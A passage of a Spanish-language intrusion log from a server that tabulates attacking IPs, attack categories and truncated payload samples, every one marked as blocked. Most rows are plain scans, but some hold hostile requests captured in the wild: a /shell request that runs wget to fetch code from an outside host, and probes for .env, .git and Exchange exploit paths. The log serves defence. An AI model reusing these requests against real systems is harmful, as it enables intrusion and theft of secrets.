| 110 | United Kingdom (Leeds) | `195.96.139.220` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 12:19:22` | 1 | `*1` | Bloqueado (`DROP` + `444`) |
| 111 | United Kingdom (Leeds) | `195.96.139.239` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-19 12:19:08` | 1 | `C\x87\x00\x00\x00\x00\x00\x8C\x00\x02=\x00\x0...` | Bloqueado (`DROP` + `444`) |
| 112 | United Kingdom (Manchester) | `185.247.137.246` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 12:18:53` | 1 | `\x01!\x01\x01\x01\x01\x01\x01` | Bloqueado (`DROP` + `444`) |
| 113 | United Kingdom (Leeds) | `87.236.176.243` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 12:18:38` | 1 | `fox a 1 -1 fox hello` | Bloqueado (`DROP` + `444`) |
| 114 | United Kingdom (Leeds) | `87.236.176.253` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-19 12:18:21` | 1 | `\x00\x0E8\x1C\xF5\x05\xA5r\xCA\xC0\xEA\x00\x0...` | Bloqueado (`DROP` + `444`) |
| 115 | United Kingdom (Manchester) | `185.247.137.220` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 12:18:05` | 1 | `OPTIONS sip:5.40.23.121 SIP/2.0` | Bloqueado (`DROP` + `444`) |
| 116 | United Kingdom (Manchester) | `185.247.137.229` | Abuso de Proxy Abierto / SOCKS / WebDAV (CONNECT, PROPFIND) | `2026-11-19 12:17:53` | 1 | `=\xE7\x00\x00\x00\x05\x01+\x0E\x01\x00` | Bloqueado (`DROP` + `444`) |
| 117 | United Kingdom (Manchester) | `185.247.137.253` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 12:17:45` | 1 | `OPTIONS * RTSP/1.0` | Bloqueado (`DROP` + `444`) |
| 118 | United Kingdom (Leeds) | `195.96.139.246` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 12:17:38` | 1 | `<?xml version='1.0'?><stream:stream version='...` | Bloqueado (`DROP` + `444`) |
| 119 | United Kingdom (Leeds) | `195.96.139.231` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-19 12:17:08` | 1 | `\x01\x00\x00\x00\x01` | Bloqueado (`DROP` + `444`) |
| 120 | United Kingdom (Leeds) | `195.96.139.227` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-19 12:16:38` | 1 | `\x12\x01\x00\x1A\x00\x00\x00\x00\x00\x00\x0B\...` | Bloqueado (`DROP` + `444`) |
| 121 | United Kingdom (Manchester) | `185.247.137.233` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-19 12:16:22` | 1 | `\xA4\x00\x00\x00\x00\x00\x00\x00\x08\x00\x00\...` | Bloqueado (`DROP` + `444`) |
| 122 | United Kingdom (Manchester) | `185.247.137.223` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 12:16:13` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 123 | United Kingdom (Leeds) | `195.96.139.232` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 12:15:52` | 1 | `*1` | Bloqueado (`DROP` + `444`) |
| 124 | United Kingdom (Leeds) | `195.96.139.244` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-19 12:15:22` | 1 | `\x00\x00\x00\x09\x00\x03\x00\x00\x00` | Bloqueado (`DROP` + `444`) |
| 125 | United Kingdom (Leeds) | `195.96.139.234` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-19 12:15:07` | 1 | `\x00\x9C\x00\x01\x1A+<M\x00\x01\x00\x00\x01\x...` | Bloqueado (`DROP` + `444`) |
| 126 | United Kingdom (Leeds) | `195.96.139.219` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 12:14:36` | 1 | `OPTIONS sip:5.40.23.121 SIP/2.0` | Bloqueado (`DROP` + `444`) |
| 127 | United Kingdom (Leeds) | `87.236.176.247` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 12:14:16` | 1 | `OPTIONS * RTSP/1.0` | Bloqueado (`DROP` + `444`) |
| 128 | United Kingdom (Leeds) | `87.236.176.241` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-19 12:14:01` | 1 | `\x03\x00\x00,'\xE0\x00\x00\x00\x00\x00Cookie:...` | Bloqueado (`DROP` + `444`) |
| 129 | United Kingdom (Leeds) | `195.96.139.228` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-19 12:13:46` | 1 | `\x80\x00\x00(\x97v\xAE\xD5\x00\x00\x00\x00\x0...` | Bloqueado (`DROP` + `444`) |
| 130 | United Kingdom (Leeds) | `87.236.176.223` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 12:12:45` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 131 | Netherlands (Groningen) | `34.90.96.148` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 11:10:40` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 132 | United States (North Bergen) | `137.184.107.68` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-19 10:32:22` | 1 | `\x00\x0E8\x01\x01\x01\x01\x01\x01\x01\x01\x00...` | Bloqueado (`DROP` + `444`) |
| 133 | United States (North Bergen) | `142.93.205.191` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 10:21:11` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 134 | United States (Des Moines) | `4.150.200.23` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-19 10:13:13` | 1 | `GET /ecp/Current/exporttool/microsoft.exchang...` | Bloqueado (`DROP` + `444`) |
| 135 | United States (Des Moines) | `172.202.114.158` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-19 10:12:25` | 1 | `GET /actuator/health HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 136 | United States (Pleasanton) | `199.165.159.89` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-19 10:09:04` | 1 | `\x16\x03\x01\x00{\x01\x00\x00w\x03\x03\xE4\xF...` | Bloqueado (`DROP` + `444`) |
| 137 | The Netherlands (Amsterdam) | `45.156.87.96` | Abuso de Proxy Abierto / SOCKS / WebDAV (CONNECT, PROPFIND) | `2026-11-19 09:42:23` | 1 | `GET http://azenv.net/ HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 138 | United States (San Antonio) | `40.80.204.71` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-19 09:37:44` | 1 | `GET /developmentserver/metadatauploader HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 139 | Taiwan (Taipei) | `35.189.161.72` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-19 09:32:08` | 1 | `GET /.git/HEAD HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 140 | United Kingdom (City of London) | `5.226.140.33` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 08:34:27` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 141 | United Kingdom (City of London) | `81.19.219.220` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-19 08:34:27` | 1 | `\x16\x03\x01\x02\x9F\x01\x00\x02\x9B\x03\x03\...` | Bloqueado (`DROP` + `444`) |
| 142 | United Kingdom (City of London) | `5.226.140.10` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-19 08:34:27` | 1 | `\x16\x03\x01\x02\x90\x01\x00\x02\x8C\x03\x03\...` | Bloqueado (`DROP` + `444`) |
| 143 | United Kingdom (City of London) | `31.14.254.62` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-19 08:34:27` | 1 | `\x16\x03\x01\x02\xA2\x01\x00\x02\x9E\x03\x03\...` | Bloqueado (`DROP` + `444`) |
| 144 | United Kingdom (London) | `200.138.46.97` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 08:34:19` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 145 | The Netherlands (Amsterdam) | `185.242.226.98` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 08:14:15` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 146 | United States (Phoenix) | `20.38.35.186` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-19 07:52:56` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 147 | Russia (St Petersburg) | `31.184.195.244` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 07:36:23` | 1 | `GET / HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 148 | United States (Des Moines) | `4.150.187.246` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-19 07:23:29` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 149 | France (Roubaix) | `91.196.152.220` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 06:27:11` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 150 | South Korea (Gwangjin-gu) | `203.236.89.88` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 05:09:13` | 1 | `GET / HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 151 | The Netherlands (Amsterdam) | `23.132.164.233` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 05:07:27` | 1 | `GET /shell?cd+/tmp;+wget+http:/\x5C/31.56.209...` | Bloqueado (`DROP` + `444`) |
| 152 | United States (North Bergen) | `161.35.107.153` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-19 04:50:01` | 1 | `\x00\x0E8\x01\x01\x01\x01\x01\x01\x01\x01\x00...` | Bloqueado (`DROP` + `444`) |
| 153 | Belgium (Brussels) | `35.240.97.242` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-19 03:54:06` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 154 | Japan (Tokyo) | `153.246.223.95` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 03:14:52` | 1 | `GET / HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 155 | United States (San Antonio) | `40.124.116.160` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-19 02:16:55` | 1 | `GET /hudson HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 156 | United States (Clifton) | `138.197.75.182` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 02:08:37` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 157 | United States (Ashburn) | `43.166.246.180` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 01:22:28` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 158 | United States (Santa Clara) | `170.106.107.87` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 01:18:02` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 159 | The Netherlands (Eygelshoven) | `176.65.148.51` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-19 00:51:17` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 160 | United States (Santa Clara) | `205.210.31.163` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-19 00:49:07` | 1 | `GET / HTTP/1.0` | Bloqueado (`DROP` + `444`) |

### 🛡️ Día 2026-11-18 (179 IPs atacantes registradas y bloqueadas)

| # | País | IP Atacante | Tipo de Ataque | Hora Detección (CET) | Reqs | Vector / Muestra de Payload | Estado |
| :-: | :--- | :--- | :--- | :--- | :-: | :--- | :--- |
| 1 | France (Massy) | `216.180.246.105` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-18 06:33:08` | 19 | `GET / HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 2 | Canada (Toronto) | `137.184.166.170` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-18 08:15:00` | 9 | `GET /wp-login.php HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 3 | Germany (Frankfurt am Main) | `167.94.146.55` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-18 21:05:23` | 6 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 4 | United States (Ann Arbor) | `66.132.186.187` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-18 14:56:12` | 6 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 5 | South Africa (Johannesburg) | `20.87.214.225` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-18 22:51:43` | 4 | `GET /wp-content/plugins/hellopress/wp_fileman...` | Bloqueado (`DROP` + `444`) |
| 6 | Switzerland (Zurich) | `20.203.179.237` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-18 14:21:58` | 4 | `GET /wp-content/plugins/hellopress/wp_fileman...` | Bloqueado (`DROP` + `444`) |
| 7 | United States (North Charleston) | `35.231.176.11` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-18 08:37:11` | 4 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 8 | Seychelles (Pier Ward) | `5.181.86.60` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-18 08:08:25` | 4 | `\x03\x00\x00/*\xE0\x00\x00\x00\x00\x00Cookie:...` | Bloqueado (`DROP` + `444`) |
| 9 | Belgium (Brussels) | `35.210.142.71` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-18 05:37:18` | 4 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 10 | Belgium (Brussels) | `35.210.216.203` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-18 05:14:48` | 4 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 11 | Belgium (Brussels) | `35.210.89.162` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-18 05:03:55` | 4 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 12 | United States (San Diego) | `71.6.167.142` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 00:44:46` | 4 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 13 | Singapore (Singapore) | `47.84.109.20` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-18 16:00:35` | 3 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 14 | United States (Ann Arbor) | `66.132.159.77` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-18 15:50:48` | 3 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 15 | United States (Chicago) | `185.180.141.37` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-18 12:00:32` | 3 | `POST /mcp HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 16 | United States (Chicago) | `185.180.141.39` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 12:00:00` | 3 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 17 | Belgium (Brussels) | `35.210.219.194` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-18 05:17:10` | 3 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 18 | Germany (Frankfurt am Main) | `164.90.214.124` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-18 02:09:24` | 3 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 19 | Hong Kong (Sheung Wan) | `45.138.12.217` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-18 02:05:15` | 3 | `GET /.env HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 20 | United States (Columbus) | `18.218.118.203` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-18 00:43:46` | 3 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 21 | United States (Dallas) | `148.153.188.246` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 00:42:55` | 3 | `GET / HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 22 | The Netherlands (Eygelshoven) | `45.74.28.187` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 23:19:39` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 23 | Malaysia (Kuala Lumpur) | `47.250.93.212` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-18 22:56:29` | 2 | `\x16\x03\x01\x00\xEE\x01\x00\x00\xEA\x03\x03I...` | Bloqueado (`DROP` + `444`) |
| 24 | United States (San Antonio) | `40.124.85.0` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-18 22:35:38` | 2 | `SSH-2.0-Go` | Bloqueado (`DROP` + `444`) |
| 25 | China (Zhengzhou) | `42.234.95.121` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 19:01:11` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 26 | China (Guancheng) | `123.161.230.177` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 19:01:05` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 27 | France (Gravelines) | `85.217.140.32` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-18 18:40:41` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 28 | Singapore (Singapore) | `47.84.191.55` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-18 16:45:58` | 2 | `\x16\x03\x01\x00\xEE\x01\x00\x00\xEA\x03\x03I...` | Bloqueado (`DROP` + `444`) |
| 29 | The Netherlands (Eygelshoven) | `45.74.28.176` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 15:09:49` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 30 | United States (North Charleston) | `34.148.112.84` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-18 14:58:06` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 31 | Türkiye (Kahramanmaraş) | `78.174.78.67` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-18 14:15:13` | 2 | `GET /wp-login.php HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 32 | Barbados (Bridgetown) | `196.3.216.31` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-18 14:01:25` | 2 | `GET /wp-login.php HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 33 | France (Gravelines) | `85.217.140.28` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-18 13:34:33` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 34 | Tunisia (Aryanah) | `102.107.239.62` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-18 13:14:27` | 2 | `GET /xmlrpc.php HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 35 | United States (Los Angeles) | `172.236.228.38` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-18 12:56:26` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 36 | Germany (Munich) | `138.246.253.24` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 12:36:15` | 2 | `GET /robots.txt HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 37 | Brazil (Mogi das Cruzes) | `128.201.51.16` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-18 12:15:30` | 2 | `GET /xmlrpc.php HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 38 | Pakistan (Faisalabad) | `119.73.116.7` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-18 12:15:30` | 2 | `GET /xmlrpc.php HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 39 | United States (Chicago) | `185.180.141.38` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 12:00:00` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 40 | Argentina (Juan Bautista Alberdi) | `181.224.223.32` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-18 11:33:11` | 2 | `GET /wp-login.php HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 41 | Trinidad and Tobago (Chaguanas) | `170.84.8.243` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-18 10:33:14` | 2 | `GET /xmlrpc.php HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 42 | Colombia (Medellín) | `201.233.199.182` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-18 09:02:03` | 2 | `GET /xmlrpc.php HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 43 | United States (Cedar Knolls) | `172.104.215.178` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-18 08:49:52` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 44 | Finland (Helsinki) | `80.66.83.80` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-18 08:28:44` | 2 | `\x03\x00\x00/*\xE0\x00\x00\x00\x00\x00Cookie:...` | Bloqueado (`DROP` + `444`) |
| 45 | United States (Cedar Knolls) | `45.33.90.118` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-18 08:17:09` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 46 | The Netherlands (Eygelshoven) | `45.74.28.158` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 06:34:08` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 47 | Belgium (Brussels) | `35.210.171.133` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-18 05:54:10` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 48 | United Kingdom (Poplar) | `192.248.150.180` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-18 04:34:58` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 49 | Hong Kong (Sheung Wan) | `45.138.12.42` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-18 03:31:00` | 2 | `GET /api/session/properties HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 50 | Poland (Warsaw) | `162.158.103.128` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-18 03:04:49` | 2 | `GET /.git/HEAD HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 51 | Germany (Frankfurt am Main) | `104.234.112.201` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-18 03:00:05` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 52 | Hong Kong (Sheung Wan) | `45.138.12.216` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-18 02:05:15` | 2 | `GET /.env HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 53 | Germany (Frankfurt am Main) | `104.234.112.203` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-18 01:40:53` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 54 | Poland (Warsaw) | `162.158.103.76` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-18 01:09:49` | 2 | `GET /.git/config HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 55 | Belgium (Brussels) | `34.156.225.10` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-18 23:56:02` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 56 | Germany (Frankfurt am Main) | `69.5.169.146` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 23:26:21` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 57 | Germany (Frankfurt am Main) | `69.5.169.155` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 23:26:21` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 58 | Germany (Frankfurt am Main) | `69.5.169.232` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-18 23:26:20` | 1 | `AMQP\x00\x00\x09\x01` | Bloqueado (`DROP` + `444`) |
| 59 | Germany (Frankfurt am Main) | `193.124.20.234` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 23:26:20` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 60 | Canada (Toronto) | `208.68.93.231` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 22:57:09` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 61 | China (Guancheng) | `123.160.223.72` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 22:56:59` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 62 | United States (Ashburn) | `34.224.84.220` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 22:17:59` | 1 | `GET /favicon.ico HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 63 | United States (Ashburn) | `44.212.42.230` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 22:10:17` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 64 | United States (Ashburn) | `54.173.117.64` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 22:05:05` | 1 | `GET /robots.txt HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 65 | United States (Ashburn) | `34.202.231.219` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 22:04:31` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 66 | The Netherlands (Amsterdam) | `160.119.71.168` | Abuso de Proxy Abierto / SOCKS / WebDAV (CONNECT, PROPFIND) | `2026-11-18 21:34:18` | 1 | `GET http://azenv.net/ HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 67 | United States (Manassas) | `162.210.192.194` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-18 21:15:31` | 1 | `GET /index.html HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 68 | Belgium (Brussels) | `35.233.85.54` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-18 20:33:45` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 69 | Germany (Frankfurt am Main) | `103.244.227.48` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 20:29:48` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 70 | United States (Los Angeles) | `72.11.128.35` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 20:16:53` | 1 | `GET /meta HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 71 | United States (Des Moines) | `20.221.59.29` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-18 20:13:07` | 1 | `GET /version HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 72 | France (Aubervilliers) | `45.77.61.56` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-18 19:32:49` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 73 | United States (Phoenix) | `20.150.211.114` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-18 19:27:25` | 1 | `MGLNDD_89.141.78.55_80` | Bloqueado (`DROP` + `444`) |
| 74 | China (Shanghai) | `27.115.124.118` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 19:04:55` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 75 | United States (San Antonio) | `20.65.202.146` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-18 19:03:13` | 1 | `GET /autodiscover/autodiscover.json?@zdi/Powe...` | Bloqueado (`DROP` + `444`) |
| 76 | China (Guancheng) | `39.149.189.24` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-18 19:01:14` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
